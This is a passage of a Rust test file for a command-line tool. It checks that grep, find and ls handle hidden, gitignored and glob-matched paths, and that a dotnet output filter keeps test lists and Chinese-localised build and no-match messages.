    assert!(grep_all.contains("ignored_dir/Ignored.cs"), "grep -a must include .gitignore dir:\n{}", grep_all);

    // Explicit hidden root penetrates .slim
    let grep_explicit = run_argv(&["grep", "QuickInfoNeedle", ".slim"]);
    assert!(grep_explicit.contains("QuickInfo.cs"), "explicit .slim root must work:\n{}", grep_explicit);

    // Default find skips .slim, ignored_dir, and *.gen.cs
    let find_default = run_argv(&["find", "*.cs"]);
    assert!(find_default.contains("src/App.cs"), "expected src/App.cs:\n{}", find_default);
    assert!(!find_default.contains(".slim"), "find must skip hidden .slim:\n{}", find_default);
    assert!(!find_default.contains("ignored_dir"), "find must skip .gitignore dir:\n{}", find_default);
    assert!(!find_default.contains("Auto.gen.cs"), "find must skip .gitignore glob:\n{}", find_default);

    // find -a includes hidden & .gitignore entries
    let find_all = run_argv(&["find", "-a", "*.cs"]);
    assert!(find_all.contains(".slim/clonedeps/QuickInfo.cs"), "find -a must include .slim:\n{}", find_all);
    assert!(find_all.contains("ignored_dir/Ignored.cs"), "find -a must include ignored_dir:\n{}", find_all);

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn ls_supports_glob_patterns_and_boundary_errors() {
    let dir = temp_dir("ls_glob_support");
    fs::create_dir_all(dir.join("Tests")).unwrap();
    fs::write(dir.join("Tests").join("TempBench.cs"), "a").unwrap();
    fs::write(dir.join("Tests").join("TempProbe.cs"), "b").unwrap();
    fs::write(dir.join("Tests").join("NormalTest.cs"), "c").unwrap();
    fs::write(dir.join("Tests").join(".hidden"), "h").unwrap();

    let ctx = ctx_for(&dir);

    let (hit, hit_val) = list_dir(&ctx, "Tests/Temp*", 1, false, 50).unwrap();
    assert!(hit.contains("TempBench.cs") && hit.contains("TempProbe.cs"), "got:\n{}", hit);
    assert!(!hit.contains("NormalTest.cs"), "unexpected match:\n{}", hit);
    assert_eq!(hit_val["count"], json!(2));

    let (empty, empty_val) = list_dir(&ctx, "Tests/NoSuch*", 1, false, 50).unwrap();
    assert!(empty.contains("no matches for pattern 'NoSuch*'"), "got:\n{}", empty);
    assert_eq!(empty_val["count"], json!(0));

    let (dot_hit, _) = list_dir(&ctx, "Tests/.*", 1, false, 50).unwrap();
    assert!(dot_hit.contains(".hidden"), "explicit dot glob should match hidden:\n{}", dot_hit);

    let missing_err = list_dir(&ctx, "NoSuchDir/Temp*", 1, false, 50).unwrap_err();
    assert_eq!(missing_err.code, "NOT_FOUND");

    let _ = fs::remove_dir_all(&dir);
}

#[test]
fn dotnet_js_preserves_list_tests_detailed_logger_no_match_and_zh_build_success() {
    use hush::denoise::{process_output, OutputRequest};
    let dir = temp_dir("dotnet_js_list_and_zh");
    let opts = GlobalOptions {
        cwd: dir.display().to_string(),
        ..Default::default()
    };

    // 1. dotnet test -t (list-tests) must preserve test list rather than collapsing to last 5 lines
    let list_raw = "以下测试可用:\n    Test_Alpha\n    Test_Beta\n    Test_Gamma\n    Test_Delta\n    Test_Epsilon\n    Test_Zeta\n";
    let list_out = process_output(OutputRequest {
        command: "dotnet test Foo.Tests.csproj --no-build -t",
        stdout: list_raw,
        stderr: "",
        cwd: &opts.cwd,
        exit_code: 0,
        duration_ms: 500,
        builtin: false,
        opts: &opts,
        source_tag: "test",
        record_stats: false,
    });
    assert_eq!(list_out.filter_name, "dotnet.js");
    assert!(list_out.text.contains("Test_Alpha") && list_out.text.contains("Test_Zeta"), "list-tests must preserve all listed tests:\n{}", list_out.text);

    // 2. dotnet test with --logger console;verbosity=detailed + warnings + no test matched must preserve message
    let no_match_raw = concat!(
        "  正在确定要还原的项目…\n",
        "C:\\work\\A.cs(10,5): warning CS8602: null ref [A.csproj]\n",
        "   NUnit3TestExecutor discovered 0 of 0 NUnit test cases\n",
        "没有测试匹配 Foo.Tests.dll 中的给定用例测试筛选器“TempShapeBenchTests”\n"
    );
    let detailed_out = process_output(OutputRequest {
        command: "dotnet test Foo.Tests.csproj --filter TempShapeBenchTests --logger console;verbosity=detailed",
        stdout: no_match_raw,
        stderr: "",
        cwd: &opts.cwd,
        exit_code: 0,
        duration_ms: 500,
        builtin: false,
        opts: &opts,
        source_tag: "test",
        record_stats: false,
    });
    assert!(detailed_out.text.contains("没有测试匹配"), "detailed logger output must preserve no-match message:\n{}", detailed_out.text);
    assert!(detailed_out.text.contains("warning CS8602 x 1"), "warnings should still be aggregated:\n{}", detailed_out.text);

    // Even without --logger detailed, no-match line must not be masked by warnings
    let plain_no_match = process_output(OutputRequest {
        command: "dotnet test Foo.Tests.csproj --filter TempShapeBenchTests",
        stdout: no_match_raw,
        stderr: "",
        cwd: &opts.cwd,
        exit_code: 0,
        duration_ms: 500,
        builtin: false,
        opts: &opts,
        source_tag: "test",
        record_stats: false,
    });
    assert!(plain_no_match.text.contains("没有测试匹配"), "plain test output must preserve no-match message:\n{}", plain_no_match.text);

    // 3. Chinese MSBuild `已成功生成。` + `0 个错误` must be preserved
    let zh_build_raw = "  正在确定要还原的项目…\n  Foo -> bin/Foo.dll\n\n已成功生成。\n    0 个警告\n    0 个错误\n\n已用时间 00:00:01.20\n";
    let zh_out = process_output(OutputRequest {
        command: "dotnet build Foo.csproj -c Release",
        stdout: zh_build_raw,
        stderr: "",
        cwd: &opts.cwd,
        exit_code: 0,
        duration_ms: 500,
        builtin: false,
        opts: &opts,
        source_tag: "test",
        record_stats: false,
    });
    assert!(zh_out.text.contains("已成功生成") && zh_out.text.contains("0 个错误"), "Chinese build success must be preserved:\n{}", zh_out.text);

    let _ = fs::remove_dir_all(&dir);
}
